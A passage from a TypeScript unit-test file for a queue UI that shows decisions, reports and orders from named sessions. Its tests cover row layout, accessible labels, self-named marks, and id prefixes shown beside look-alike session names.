      cells: { tags: [{ glyph: "pause", count: 1, word: "1 next turn" }], fact: "Answer R1", extras: [] },
    },
    {
      name: "an order's images and the account ride only the row's title and accessible name",
      item: buildItem({ kind: "message", status: "answered", answeredAt: "2026-11-12T12:26:40.118Z", attachments: [{ id: 1 }, { id: 2 }] }),
      isAccountShown: true,
      cells: { tags: [], fact: "Order", extras: ["work-dev", "2 images"] },
    },
  ];
  for (const row of rows) test(row.name, () => assert.deepEqual(call("getRowCellsQ", { item: row.item, copies: [row.item] }, row.isAccountShown ?? false), row.cells));

  test("an order to several sessions all still waiting reads none received and draws no tag", () => {
    const copies = ["answered", "delivering"].map((status, index) => buildItem({ id: 90 + index, kind: "message", status, sendId: "send-1", answeredAt: "2026-11-12T12:26:40.118Z" }));
    assert.deepEqual(call("getRowCellsQ", { item: copies[0], copies }, false), { tags: [], fact: "0 of 2", extras: [] });
  });

  // spec §4.2: one line on fixed columns — an empty fact cell keeps its place; an untagged row draws no tag cell, its title spans that column
  test("a row lays its cells in column order, its queue number, name, title, fact, age, chevron, no tag cell on an untagged row and an empty fact cell kept", () => {
    const view = { isNameShown: true, isAccountShown: false, tabStopId: 41 };
    const tree = render("QueueRowQ", { row: call("getSingleRowQ", buildItem({ kind: "report", session: buildSession({ name: "harbor" }) })), isSelected: false, cols: ["tag", "fact"], view, onSelect: () => undefined, onOrder: () => undefined });
    const [option] = findNodes(tree, (node) => node.props?.role === "option");
    const slots = (option?.children ?? []).flatMap((child) => (typeof child === "object" && child !== null ? [String((child as RenderedNode).props?.className ?? "")] : []));
    const empty = ["queue-row-fact"].map((name) => collectText(byClass(tree, name)[0] as RenderedNode));
    const [number] = byClass(tree, "queue-row-id");
    assert.deepEqual(
      [slots, collectText(number as RenderedNode), findNodes(number as RenderedNode, (node) => node.props?.atom === "MachineString").length, collectText(byClass(tree, "queue-row-who")[0] as RenderedNode), empty],
      [["queue-row-id", "queue-row-who", "queue-row-title", "queue-row-fact", "queue-row-age", "queue-row-chevron block"], "#41", 1, "harbor self", [""]],
    );
  });

  // spec §4.2: what is off the row — the account, a name's start-directory mark — stays in the row's title and accessible name
  test("a row's accessible name starts with its queue number and, with its title, carries its fact, the account and a start directory's mark", () => {
    const view = { isNameShown: true, isAccountShown: true, tabStopId: 41 };
    const item = buildItem({ isApprovalClass: true, session: buildSession({ name: "harbor", isNameRegistered: false }) });
    const [option] = findNodes(render("QueueRowQ", { row: call("getSingleRowQ", item), isSelected: false, cols: ["tag", "fact"], view, onSelect: () => undefined, onOrder: () => undefined }), (node) => node.props?.role === "option");
    assert.deepEqual(
      [option?.props.title, String(option?.props["aria-label"]).replace(/posted .*$/, "posted")],
      ["2 options · work-dev · start directory", `#41, Decision from harbor: ${item.title}, Approval, 2 options, work-dev, start directory, posted`],
    );
  });

  test("with exactly one session ticked a row paints no name column", () => {
    const view = { isNameShown: false, isAccountShown: false, tabStopId: 41 };
    const tree = render("QueueRowQ", { row: call("getSingleRowQ", buildItem({ session: buildSession({ name: "harbor" }) })), isSelected: false, cols: ["tag", "fact"], view, onSelect: () => undefined, onOrder: () => undefined });
    assert.deepEqual([byClass(tree, "queue-row-who").length, collectText(tree).includes("harbor")], [0, false]);
  });

  // spec §4.4: an arrival carries no mark of its own — no badge on its face, no New in its name
  test("an arrived row paints no badge and its name has no New", () => {
    const view = { isNameShown: true, isAccountShown: false, tabStopId: 41 };
    const tree = render("QueueRowQ", { row: call("getSingleRowQ", buildItem({ kind: "report" })), isSelected: false, cols: ["tag", "fact"], isNew: true, view, onSelect: () => undefined, onOrder: () => undefined, onSeen: () => undefined });
    const [option] = findNodes(tree, (node) => node.props?.role === "option");
    assert.deepEqual([findNodes(tree, (node) => node.props?.atom === "Badge").length, /\bNew\b/.test(String(option?.props["aria-label"]))], [0, false]);
  });

  // spec §4.2: the name column holds one line — a start directory's mark rides the row's title; one name stands for one session alone
  const whoRows = [
    { name: "an unregistered name of one session stands alone on its line", session: { name: "atrium-hooks", isNameRegistered: false }, copies: 1, lines: ["atrium-hooks"] },
    { name: "an order to several sessions names their count, never a directory", session: { name: "atrium-hooks", isNameRegistered: false }, copies: 2, lines: ["2 sessions"] },
  ];
  for (const row of whoRows) {
    test(`row name column: ${row.name}`, () => {
      const item = buildItem({ kind: "message", sendId: "send-1", session: buildSession(row.session) });
      const copies = Array.from({ length: row.copies }, (_, index) => ({ ...item, id: item.id + index }));
      const tree = render("RowWhoQ", { row: { id: item.id, item, copies } });
      assert.deepEqual(findNodes(tree, (node) => typeof node.props?.className === "string" && node.props.className.startsWith("queue-row-")).map((node) => collectText(node)), row.lines);
    });
  }

  // one row rule: every name a session wrote for itself takes the page's own mark beside it, never in it; a start directory, an id or a count never
  const relay398 = getRelayThreadFixture().items.find((copy) => copy.id === 398)!;
  const markedCell = (name: string) => ({ name, tip: `${name} (self-named)`, mark: { text: "self", tip: "self-named", isHidden: true }, isMarkInName: false });
  const unmarkedCell = (name: string) => ({ name, tip: name, mark: undefined, isMarkInName: false });
  const rowMarks = [
    { name: "a decision from a registered name", item: buildItem({ session: buildSession({ name: "atrium" }) }), copies: 1, cell: markedCell("atrium") },
    { name: "a report from a registered name", item: buildItem({ kind: "report", session: buildSession({ name: "atrium" }) }), copies: 1, cell: markedCell("atrium") },
    { name: "a relay from a registered sender", item: relay398, copies: 1, cell: markedCell("atrium") },
    { name: "a decision from a start-directory name", item: buildItem({ session: buildSession({ name: "atrium-hooks", isNameRegistered: false }) }), copies: 1, cell: unmarkedCell("atrium-hooks") },
    { name: "a relay from a sender that registered none", item: { ...relay398, relay: { ...relay398.relay!, sender: withSenderKey({ ...relay398.relay!.sender, selfDeclaredName: null }) } }, copies: 1, cell: unmarkedCell(relay398.relay!.sender.sessionIdPrefix) },
    { name: "an order to several registered sessions", item: buildItem({ kind: "message", sendId: "send-1" }), copies: 2, cell: unmarkedCell("2 sessions") },
  ];
  for (const row of rowMarks) {
    test(`row self mark: ${row.name}`, () => {
      const copies = Array.from({ length: row.copies }, (_, index) => ({ ...row.item, id: row.item.id + index }));
      const tree = render("RowWhoQ", { row: { id: 1, item: row.item, copies } });
      const [name] = byClass(tree, "queue-row-name");
      const [mark] = byClass(tree, "queue-row-mark");
      const isMarkInName = mark !== undefined && name !== undefined && findNodes(name, (node) => node === mark).length > 0;
      assert.deepEqual({ name: collectText(name!), tip: name?.props.title, mark: mark && { text: collectText(mark), tip: mark.props.title, isHidden: mark.props["aria-hidden"] === "true" }, isMarkInName }, row.cell);
    });
  }

  // the row's accessible name replaces its children → it says the mark in words, and a start directory as its own fact
  const rowLabels = [
    { name: "a registered decision", item: buildItem(), label: "Decision from glass-atrium (self-named): Pick the migration order" },
    { name: "a registered report", item: buildItem({ kind: "report", title: "Nightly sweep done" }), label: "Report from glass-atrium (self-named): Nightly sweep done" },
    { name: "a start-directory decision", item: buildItem({ session: buildSession({ isNameRegistered: false }) }), label: "Decision from glass-atrium: Pick the migration order" },
  ];
  for (const row of rowLabels) {
    test(`row accessible name: ${row.name} reads its sender as the mark says`, () => {
      const view = { isNameShown: true, isAccountShown: false, tabStopId: 41 };
      const [option] = findNodes(render("QueueRowQ", { row: call("getSingleRowQ", row.item), isSelected: false, cols: ["tag", "fact"], view, onSelect: () => undefined, onOrder: () => undefined }), (node) => node.props?.role === "option");
      const label = String(option?.props["aria-label"]);
      assert.deepEqual([label.split(", ").slice(0, 2), label.includes("start directory")], [[`#${row.item.id}`, row.label], row.item.session.isNameRegistered === false]);
    });
  }
});

describe("the sheet's letterhead and record", () => {
  const item = buildItem({ status: "unacked", canResend: true, ...buildMisses(3), answer: { code: "R1" }, answeredAt: "2026-11-12T12:26:40.118Z", answerRecord: { route: "answer", signal: "fetch_metadata" }, session: buildSession({ name: "quartz", state: "live" }) });

  test("an answered decision's date line holds the receipt badge alone", () => {
    const facts = findNodes(render("LetterheadFactsQ", { item }), (node) => node.props?.atom === "Badge").map((node) => collectText(node));
    assert.deepEqual([facts, collectText(render("LetterheadFactsQ", { item })).includes("Answer R1")], [["Not received"], false]);
  });

  test("the date line's time reads the spec's dated form and its title carries the answer record", () => {
    const tree = render("LetterheadTimeQ", { item });
    const [time] = findNodes(tree, (node) => typeof node.props?.title === "string");
    assert.equal(time?.props.title, "Answered 2026-11-12 21:26 KST through the monitor (same-origin request)");
    assert.ok(collectText(tree).endsWith("2026-11-12 21:26 KST"), collectText(tree));
  });

  test("the sheet's date line comes first in its body: the facts, then the time", () => {
    const tree = renderSheet({ item, queue: buildQueue().queue });
    const [line] = byClass(tree, "queue-date-line");
    const [body] = byClass(tree, "queue-sheet-body");
    assert.deepEqual([body?.children[0] === line, collectText(line as RenderedNode).replace(/\s+/g, " ").trim()], [true, "Not received Answered 2026-11-12 21:26 KST"]);
  });

  // the rail's row of the sheet's own session, under the name its items carry
  const SHEET_SESSIONS = buildSessions({ region: { status: "ready", data: { sessions: [buildSessionRow({ name: "glass-atrium" })], hasMore: false }, error: null, busy: false } });
  test("the sheet's head holds the way back, the item's queue number, the kind tag and name as its h2, the ? on names, the position and the stepping", () => {
    const { calls, queue } = buildQueue({ steps: { index: 0, count: 8, prevId: null, nextId: 7 }, sessions: SHEET_SESSIONS });
    const tree = renderSheet({ item: buildItem(), queue });
    const [head] = byClass(tree, "card-head");
    const buttons = findNodes(head as RenderedNode, (node) => node.type === "button");
    for (const button of buttons) if (!button.props.disabled) (button.props.onClick as () => void)();
    const parts = ((head as RenderedNode).children ?? []).flatMap((child) => (typeof child === "object" && child !== null ? [child as RenderedNode] : []));
    const [number] = byClass(head as RenderedNode, "queue-sheet-id");
    assert.deepEqual(
      [parts.map((part) => (byClass(part, "queue-names-hint").length > 0 ? "queue-names-hint" : String(part.props?.className ?? ""))), collectText(number as RenderedNode), findNodes(number as RenderedNode, (node) => node.props?.atom === "MachineString").length, number?.props.title],
      [["queue-back", "queue-sheet-id", "card-title", "queue-names-hint", "queue-steps"], "#41", 1, undefined],
    );
    assert.deepEqual(buttons.map((button) => [button.props["aria-label"], button.props.title, Boolean(button.props.disabled)]), [["Back to the list", "Back to the list (Esc)", false], ["Previous item", "Previous item", true], ["Next item", "Next item", false]]);
    assert.equal(collectText(findNodes(head as RenderedNode, (node) => node.type === "h2")[0] as RenderedNode).replace(/\s+/g, " ").trim(), "Decision from glass-atrium (self-named)");
    assert.ok(collectText(head as RenderedNode).includes("1 of 8"));
    assert.deepEqual(getPlain(calls), [["back"], ["selectRow", 7]]);
  });

  // the count rides the back control's name; its painted badge stands beside the glyph-only square, hidden from the name's reader
  test("rows that arrived while the sheet is open are counted on the way back, in its name and in a badge beside it", () => {
    const { queue } = buildQueue({ list: { status: "ready", data: { items: [], nextCursor: null }, newIds: [50, 51] } });
    const [head] = byClass(renderSheet({ item: buildItem(), queue }), "card-head");
    const [back] = findNodes(head as RenderedNode, (node) => node.type === "button" && /^Back to the list/.test(String(node.props["aria-label"])));
    const hidden = findNodes(head as RenderedNode, (node) => node.props?.["aria-hidden"] === "true" && findNodes(node, (child) => child.props?.atom === "Badge").length > 0);
    assert.deepEqual(
      [back?.props["aria-label"], findNodes(back as RenderedNode, (node) => node.props?.atom === "Badge").length, hidden.map((node) => collectText(node))],
      ["Back to the list, 2 new in the list", 0, ["2"]],
    );
  });

  // spec §12.5: a glyph-only control → no text on its face, one glyph, the act in its name, the name and its key in its tooltip
  const iconControls = [
    { name: "the way back", tree: () => renderSheet({ item: buildItem(), queue: buildQueue().queue }), label: "Back to the list", glyph: "arrow-left", title: "Back to the list (Esc)" },
    { name: "the previous item", tree: () => renderSheet({ item: buildItem(), queue: buildQueue({ steps: { index: 1, count: 3, prevId: 5, nextId: 7 } }).queue }), label: "Previous item", glyph: "chevron-up", title: "Previous item" },
    { name: "the next item", tree: () => renderSheet({ item: buildItem(), queue: buildQueue({ steps: { index: 1, count: 3, prevId: 5, nextId: 7 } }).queue }), label: "Next item", glyph: "chevron-down", title: "Next item" },
    { name: "the viewer's zoom out", tree: () => renderViewer(), label: "Zoom out", glyph: "minus", title: "Zoom out (-)" },
    { name: "the viewer's zoom in", tree: () => renderViewer(), label: "Zoom in", glyph: "plus", title: "Zoom in (+)" },
    { name: "the viewer's fit", tree: () => renderViewer(), label: "Fit to window", glyph: "maximize", title: "Fit to window (0)" },
    { name: "the viewer's previous image", tree: () => renderViewer(), label: "Previous image", glyph: "chevron-left", title: "Previous image (←)" },
    { name: "the viewer's next image", tree: () => renderViewer(), label: "Next image", glyph: "chevron-right", title: "Next image (→)" },
    { name: "the viewer's close", tree: () => renderViewer(), label: "Close", glyph: "x", title: "Close (Esc)" },
  ];
  for (const row of iconControls) {
    test(`${row.name} is a ghost icon button: one glyph, no text, named for its act, its tooltip the name and its key`, () => {
      const [button] = findNodes(row.tree(), (node) => node.type === "button" && node.props["aria-label"] === row.label);
      const classes = String(button?.props.className ?? "").split(" ");
      const glyphs = findNodes(button as RenderedNode, (node) => node.props?.atom === "Icon").map((node) => node.props.name);
      assert.deepEqual([classes.includes("ghost") && classes.includes("icon"), collectText(button as RenderedNode).trim(), glyphs, button?.props.title], [true, "", [row.glyph], row.title]);
    });
  }

  // spec §9.8 / §12.5: re-sending a file is a re-send → it keeps its word, the quiet tier, never a bare glyph
  test("a failed upload's Try again is a quiet word button: its word on its face and no glyph", () => {
    const tree = render("ImageFailureLineQ", { text: "shot-3.png could not be uploaded.", retryId: "box-retry", onRetry: () => undefined });
    const [button] = findNodes(tree, (node) => node.type === "button");
    const classes = String(button?.props.className ?? "").split(" ");
    assert.deepEqual([classes.includes("ghost"), classes.includes("icon"), collectText(button as RenderedNode).trim(), findNodes(button as RenderedNode, (node) => node.props?.atom === "Icon").length], [true, false, "Try again", 0]);
  });

  // the session's facts ride its name; the id or the account shows only while it tells two loaded sessions apart
  const twin = buildSession({ id: "b7c6d5e4-0000-4000-8000-000000000001" });
  const elsewhere = buildSession({ id: "c1d2e3f4-0000-4000-8000-000000000002", name: "quartz", profileLabel: ".claude-personal", cwd: "/Users/owner/Desktop/git/quartz", cwdTail: "git/quartz" });
  const nameRows = [
    { name: "a name no other loaded session carries stands alone", items: [buildItem()], expected: "glass-atrium (self-named)" },
    { name: "a name two loaded sessions share takes the 8-character id", items: [buildItem(), buildItem({ id: 42, session: twin })], expected: "glass-atrium (self-named) 6f1c2a9e" },
    { name: "items from more than one account add the account", items: [buildItem(), buildItem({ id: 42, session: elsewhere })], expected: "glass-atrium (self-named) · work-dev" },
  ];
  for (const row of nameRows) {
    test(`the sheet's session name: ${row.name}`, () => {
      const { queue } = buildQueue({ list: { status: "ready", data: { items: row.items, nextCursor: null }, newIds: [] }, sessions: SHEET_SESSIONS });
      const [name] = byClass(renderSheet({ item: row.items[0], queue }), "queue-letter-name");
      assert.equal(collectText(name as RenderedNode).replace(/\s+/g, " ").trim(), row.expected);
    });
  }

  // the id tells two sessions apart → never cut: its own element beside the mark, the account alone in the note that cuts
  test("the sheet head draws a shared name's id as the rows' id element after its mark, and only the account in the note", () => {
    const items = [buildItem(), buildItem({ id: 42, session: twin }), buildItem({ id: 43, session: elsewhere })];
    const { queue } = buildQueue({ list: { status: "ready", data: { items, nextCursor: null }, newIds: [] }, sessions: SHEET_SESSIONS });
    const [name] = byClass(renderSheet({ item: items[0], queue }), "queue-letter-name");
    const parts = findNodes(name as RenderedNode, (node) => node !== name && String(node.props?.className ?? "").startsWith("queue-letter-"));
    const [id] = byClass(name as RenderedNode, "queue-letter-id");
    assert.deepEqual(
      {
        order: parts.map((part) => String(part.props.className)),
        id: findNodes(id as RenderedNode, (node) => node.props?.atom === "MachineString").map((node) => collectText(node)),
        note: byClass(name as RenderedNode, "queue-letter-note").map((node) => collectText(node)),
      },
      { order: ["queue-letter-text", "queue-letter-self font-normal text-dim", "queue-letter-id", "queue-letter-note"], id: ["6f1c2a9e"], note: ["· work-dev"] },
    );
  });

  // the head is where the owner acts → a registered name is said as the session's own writing, by a page-drawn element beside the name, never in it
  const headRows = [
    { name: "a registered decision", item: buildItem(), head: "Decision from glass-atrium (self-named)", suffix: "(self-named)" },
    { name: "a registered report", item: buildItem({ kind: "report" }), head: "Report from glass-atrium (self-named)", suffix: "(self-named)" },
    { name: "a start-directory decision", item: buildItem({ session: buildSession({ isNameRegistered: false }) }), head: "Decision from glass-atrium start directory", suffix: null },
  ];
  for (const row of headRows) {
    test(`the sheet's head: ${row.name} reads as its name says who wrote it`, () => {
      const [head] = byClass(renderSheet({ item: row.item, queue: buildQueue({ sessions: SHEET_SESSIONS }).queue }), "card-head");
      const [h2] = findNodes(head as RenderedNode, (node) => node.type === "h2");
      const [name] = byClass(head as RenderedNode, "queue-letter-text");
      const suffixes = findNodes(head as RenderedNode, (node) => collectText(node).trim() === "(self-named)" && typeof node.props?.className === "string");
      const isSuffixInName = suffixes.some((suffix) => name !== undefined && findNodes(name, (node) => node === suffix).length > 0);
      assert.deepEqual(
        [collectText(h2 as RenderedNode).replace(/\s+/g, " ").trim(), suffixes.map((suffix) => collectText(suffix).trim())[0] ?? null, isSuffixInName],
        [row.head, row.suffix, false],
      );
    });
  }

  // a report's foot names who hears of it in its sentences → a hyphenated name stays on one line
  const footRows = [
    { name: "a report's", item: buildItem({ kind: "report" }) },
    { name: "a report's with an order typed", item: buildItem({ kind: "report" }), draft: { text: "Ship it" } },
  ];
  for (const row of footRows) {
    test(`${row.name} foot keeps the session's hyphenated name whole wherever its sentences say it`, () => {
      const { queue } = buildQueue({ sessions: SHEET_SESSIONS, ...(row.draft ? { drafts: { [row.item.id]: row.draft } } : {}) });
      const shape = getUnbrokenShape(byClass(renderSheet({ item: row.item, queue }), "card-foot"), "glass-atrium");
      assert.ok(shape.said > 0 && shape.whole === shape.said, JSON.stringify(shape));
    });
  }

  // a name the session wrote can copy another's → every session the page loaded is compared after normalizing, and a name that could be mistaken shows the id
  const CONFUSED_ID = "5e55a000-1b2c-4d3e-8f4a-5b6c7d8e9f01";
  const CONFUSED = CONFUSED_ID.slice(0, 8);
  const OTHER = OTHER_RAIL_ID.slice(0, 8);
  const OWN = SESSION_ID.slice(0, 8);
  const railOf = (overrides: Record<string, unknown>) => buildSessionRow({ id: CONFUSED_ID, cwd: "/Users/owner/Desktop/git/meadow", cwdTail: "git/meadow", ...overrides });
  const relayed = getRelayThreadFixture().items.find((copy) => copy.id === 412)!;
  const relayFrom = (selfDeclaredName: string) => ({ ...relayed, relay: { ...relayed.relay!, sender: withSenderKey({ ...relayed.relay!.sender, sessionIdPrefix: CONFUSED, selfDeclaredName, cwdTail: "git/sender" }) } });
  const confusableRows = [
    { name: "a name and the same name in another case with a trailing space show both ids", items: [buildItem({ session: buildSession({ name: "Harbor" }) })], rail: [railOf({ name: "harbor " })], shown: [CONFUSED, OWN] },
    { name: "a full-width copy of a name shows both ids", items: [buildItem({ session: buildSession({ name: "ｈａｒｂｏｒ" }) })], rail: [railOf({ name: "harbor" })], shown: [CONFUSED, OWN] },
    { name: "a copy of a name with an invisible character inside shows both ids", items: [buildItem({ session: buildSession({ name: "Harbor" }) })], rail: [railOf({ name: "har\u200bbor" })], shown: [CONFUSED, OWN] },
    { name: "a copy of a name with a look-alike letter shows both ids", items: [buildItem({ session: buildSession({ name: "harbor" }) })], rail: [railOf({ name: "harb\u043er" })], shown: [CONFUSED, OWN] },
    { name: "a registered name equal to another session's id prefix shows the id", items: [buildItem({ session: buildSession({ name: OTHER }) })], rail: [buildSessionRow({ id: OTHER_RAIL_ID, name: "meadow", cwd: "/Users/owner/Desktop/git/meadow", cwdTail: "git/meadow" })], shown: [OTHER, OWN] },
    { name: "a registered name equal to another session's start-directory name shows the id", items: [buildItem({ session: buildSession({ name: "meadow" }) })], rail: [railOf({ name: "quartz" })], shown: [CONFUSED, OWN] },
    { name: "two start-directory names alike show both ids", items: [buildItem({ session: buildSession({ name: "glass-atrium", isNameRegistered: false }) })], rail: [railOf({ name: "glass-atrium", isNameRegistered: false, cwd: "/Users/owner/Desktop/git/glass-atrium", cwdTail: "git/glass-atrium" })], shown: [CONFUSED, OWN] },
    { name: "a relay sender's name and an Orders recipient's alike show both ids", relays: [relayFrom("Hermes")], orders: [buildItem({ id: 77, kind: "message", status: "delivered", sendId: "s-77", answeredAt: "2026-11-12T12:26:40.118Z", session: buildSession({ name: "hermes" }) })], rail: [], shown: [CONFUSED, OWN] },
    { name: "unrelated names show none", items: [buildItem({ session: buildSession({ name: "harbor" }) })], rail: [railOf({ name: "meadow" })], shown: [] },
    { name: "one session read from several sources is no copy of itself", items: [buildItem({ session: buildSession({ name: "harbor" }) })], rail: [buildSessionRow({ name: "harbor" })], shown: [] },
  ];
  for (const row of confusableRows) {
    test(`the page's names: ${row.name}`, () => {
      const { queue } = buildQueue({
        list: { status: "ready", data: { items: row.items ?? [], nextCursor: null }, newIds: [] },
        relays: { thread: { status: "ready", hasRead: true, items: row.relays ?? [], nextCursor: null, error: null, refusals: [], refusalCutAt: null } },
        orders: buildOrders({ thread: { status: "ready", items: row.orders ?? [], nextCursor: null, error: null } }),
        sessions: buildSessions({ region: { status: "ready", data: { sessions: row.rail, hasMore: false }, error: null, busy: false } }),
      });
      const names = (screen.getPageNamesQ as (q: unknown) => Map<string, { idPrefix?: string }>)(queue);
      assert.deepEqual([...names].filter(([, who]) => who.idPrefix !== undefined).map(([prefix, who]) => [prefix, who.idPrefix]).sort(), row.shown.sort().map((prefix) => [prefix, prefix]));
    });
  }

  // the id shows in each place the name is drawn, as text beside the name, not only in a tooltip
  test("a confusable name shows its id on its row, its sheet head, its rail entry and its Orders recipient", () => {
    const item = buildItem({ session: buildSession({ name: "Harbor" }) });
    const order = buildItem({ id: 77, kind: "message", status: "delivered", sendId: "s-77", answeredAt: "2026-11-12T12:26:40.118Z", session: buildSession({ name: "Harbor" }) });
    const sessions = buildSessions({ region: { status: "ready", data: { sessions: [railOf({ name: "harbor " })], hasMore: false }, error: null, busy: false } });
    const { queue } = buildQueue({ sessions, orders: buildOrders({ thread: { status: "ready", items: [order], nextCursor: null, error: null } }) });
    const listed = withList(queue, [item]);
    const [group] = listed.groups as unknown[];
    const rowTree = render("QueueGroupQ", { group, queue: listed, view: { isNameShown: true, isAccountShown: false, tabStopId: null } });
    const [option] = findNodes(rowTree, (node) => node.props?.role === "option");
    const [title] = byClass(rowTree, "queue-row-title");
    const [head] = byClass(renderSheet({ item, queue: listed }), "queue-letter-name");
    const [railId] = byClass(railRowOf(renderCard("SessionsRegionQ", { queue: listed }), CONFUSED_ID), "queue-rail-id");
    const [recipient] = byClass(renderCard("OrdersViewQ", { queue: listed }), "queue-recipient");
    assert.deepEqual(
      [String(option?.props["aria-label"]).startsWith(`#${item.id}, Decision from Harbor (self-named) · ${OWN}: `), collectText(title as RenderedNode).trim().startsWith(OWN), collectText(head as RenderedNode).replace(/\s+/g, " ").trim(), collectText(railId as RenderedNode).trim(), collectText(recipient as RenderedNode).includes(OWN)],
      [true, true, `Harbor (self-named) ${OWN}`, CONFUSED, true],
    );
  });

  const notReceivedRows = [
    { name: "names Resend where it is offered", canResend: true, line: "quartz did not acknowledge it. Resend offers it again." },
    { name: "names no Resend where none is offered", canResend: false, line: "quartz did not acknowledge it." },
  ];
  for (const row of notReceivedRows) {
    test(`a not received answer's one state line ${row.name}`, () => {
      const tree = render("CardStateQ", { item: { ...item, canResend: row.canResend }, cliPath: CLI_PATH });
      assert.deepEqual(findNodes(tree, (node) => node.type === "p").map(getLineText), [row.line]);
    });
  }

  test("the folded question opens on the system chevron", () => {
    const [summary] = findNodes(render("OriginalQuestionQ", { item }), (node) => node.type === "summary");
    assert.ok(findNodes(summary as RenderedNode, (node) => node.props?.atom === "DisclosureChevron").length === 1);
  });
});

describe("loading and empty states", () => {
  test("each loading body names its source once and the list head counts nothing before the first read", () => {
    const { queue } = buildQueue();
    const loading = { ...withList(queue, []), list: { status: "loading", data: null, error: null, readAt: null, newIds: [] } };
    const [placeholder] = findNodes(render("ListBodyQ", { queue: loading, items: [], visible: [] }), (node) => node.props?.atom === "LoadingPlaceholder");
    const [card] = findNodes(render("QueueListQ", { queue: loading }), (node) => node.props?.atom === "Card");
    assert.deepEqual([placeholder?.props.label, card?.props.sub ?? null], ["the queue", null]);
  });

  test("an empty thread names the ticked sessions, over one sentence on what fills it", () => {
    const tree = render("ThreadEmptyQ", { names: ["quartz"] });
    const [empty] = findNodes(tree, (node) => node.props?.atom === "EmptyState");
    assert.deepEqual({ message: empty?.props.message, hint: empty?.props.hint }, { message: "No orders to quartz yet", hint: "An order appears here once you send one." });
  });

  test("a refusal reason that ends its own sentence gets no second period", () => {
    assert.equal(call("getRefusalReasonQ", { status: 409, data: { reason: "quartz ended, send again." } }), "Refused: quartz ended, send again.");
  });
});

describe("Orders after a send", () => {
  test("of the sheet's acts only a sent report's line names an order, the report itself, so its Show opens it", () => {
    const report = buildItem({ id: 61, kind: "report", session: buildSession({ name: "meadow" }) });
    const lines = ["seen", "reply", "later"].map((action) => call("getActionStatusQ", report, action));
    assert.deepEqual(lines, ["Marked as read", { text: "✓ Order sent to meadow", orderId: 61 }, "Moved to the end of Reports"]);
  });

  test("a recipient's Resend is an edged small button", () => {
    const tree = render("RecipientRowQ", { copy: buildItem({ kind: "message", status: "unacked", canResend: true }), onResend: () => undefined });
    assert.deepEqual(buttonLabelled(tree, "Resend").map((node) => node.props.className), ["btn sm"]);
  });

  test("the thumbnails' count leaves out an image that failed to upload", () => {
    const shots = [{ status: "stored", bytes: 2048 }, { status: "failed", bytes: 139 * 1024 }];
    assert.deepEqual([call("getImageCountLineQ", shots), call("getImageCountLineQ", [shots[1]])], ["1 image · 2 KB", ""]);
  });

  test("the viewer is one picture over one foot bar: name · size · place, the zoom, previous / next and Close", () => {
    const steps: unknown[] = [];
    const tree = renderViewer((next: unknown) => steps.push(next));
    const [surface] = findNodes(tree, (node) => node.props?.atom === "DetailSurface");
    for (const label of ["Previous image", "Next image"]) for (const button of findNodes(tree, (node) => node.props?.["aria-label"] === label)) (button.props.onClick as () => void)();
    const closes = findNodes(tree, (node) => node.type === "button" && node.props["aria-label"] === "Close");
    assert.deepEqual([surface?.props.bare, surface?.props.footer ?? null, steps, closes.length, collectText(tree).split("shot-2.png").length - 1], [true, null, [0, 2], 1, 1]);
  });
});

function renderViewer(onStep: (next: unknown) => unknown = () => undefined): RenderedNode {
  const images = IMAGE_ID.map((id, index) => ({ id, name: `shot-${index + 1}.png`, bytes: 1024 * 1024, width: 800, height: 600 }));
  return render("ImageViewerQ", { images, index: 1, onStep, onClose: () => undefined });
}

// the page's fixed sentences, as the page builds them
describe("twelve words a sentence", () => {
  const occupant = { profileLabel: "personal", cwdTail: "wt/owner-queue", sessionIdPrefix: "9b2e7c41" };
  const marked = (bgId: string | null) => buildSession({ marker: { setAt: "2026-11-10T06:20:11.204Z", bgId } });
  const noteOf = (item: unknown) => call<Array<Array<string | { machine: string }>>>("getCardNotesQ", item).map(getNoteText);
  const strings = () => [
    vm.runInContext("RAIL_HINT_Q.TEXT", screen) as string,
    ...noteOf(buildItem({ session: marked("bg-7f3a") })),
    ...noteOf(buildItem({ session: marked(null) })),
    ...noteOf(buildItem({ status: "resume_pending", skipReason: { kind: "shared_worktree", markedOccupants: [occupant], hasUnmarkedOccupant: false } })),
    ...findNodes(render("SheetFootQ", { item: buildItem({ isApprovalClass: true }), draft: {}, queue: buildQueue().queue, isBusy: false, error: null }), (node) => typeof node.children?.[0] === "string" && String(node.children[0]).startsWith("Approval:")).map((node) => collectText(node)),
    call<string>("getNextTurnSentenceQ", ["meadow"], "this"),
    call<string>("getNextTurnSentenceQ", ["meadow", "harbor"]),
    ...(vm.runInContext("Object.values(RELAY_REFUSAL_Q)", screen) as Array<[string, (names: unknown) => string]>)
      .map(([label, getSentence]) => `${label} — ${getSentence({ sender: "harbor", recipient: "meadow" })}`),
    ...noteOf(buildItem({ status: "resume_pending", skipReason: { kind: "shared_worktree", markedOccupants: [], hasUnmarkedOccupant: true } })),
    collectText(render("AnswerLineQ", { item: buildItem({ status: "answered", isAnsweredOutside: true, answeredAt: "2026-11-19T05:30:00.000Z" }) })),
    vm.runInContext("RELAY_NO_LOGIN_Q", screen) as string,
    ...["ended", "dead", "replaced"].flatMap((exitReason) => ["decision", "report"].map((kind) => call<string>("getStuckNoteQ", buildItem({ kind, session: buildSession({ exitReason }) })))),
    call<string>("getStuckNoteQ", buildItem({ status: "delivering", session: buildSession({ state: "live" }) })),
    ...["answered", "delivering", "unacked"].map((status) => collectText(render("CardStateQ", {
      item: buildItem({ status, canRemove: true, canResend: status === "unacked", ...buildMisses(3), session: buildSession({ name: "meadow", state: "live", isWaiting: true }) }),
    }))),
    collectText(render("SentOnFromLineQ", { item: buildItem({ sentOn: { fromId: 41, toId: null } }) })),
    ...(vm.runInContext("Object.values(PROMPT_Q)", screen) as string[]),
  ];

  test("every sentence the page renders is twelve words or fewer", () => {
    const texts = strings();
    assert.deepEqual([texts.every((text) => text.length > 0), getLongSentences(texts)], [true, []], JSON.stringify(texts));
  });
});

// a local program's claim, answered at the terminal alone → the card shows what the server hands it and offers no answer
describe("the permission-prompt card", () => {
  const CLAIM = "Reported by a program on this computer, not verified.";
  const TERMINAL = "Answer it in the session's terminal.";
  const textOf = (node: RenderedNode) => collectText(node).replace(/\s+/g, " ").trim();
  const getCall = (overrides: Record<string, unknown> = {}) => ({ tool: "Bash", summary: "git", isWithheld: false, reportedAt: "2026-11-13T05:12:00.000Z", ...overrides });
  const promptItem = (facts: Record<string, unknown> = {}, overrides: Record<string, unknown> = {}) => buildItem({
    id: 91, kind: "report", title: "Waiting at a permission prompt", body: "Fixed words of the server.", options: [], recommendedCode: null, askedAt: "2026-11-13T05:12:00.000Z",
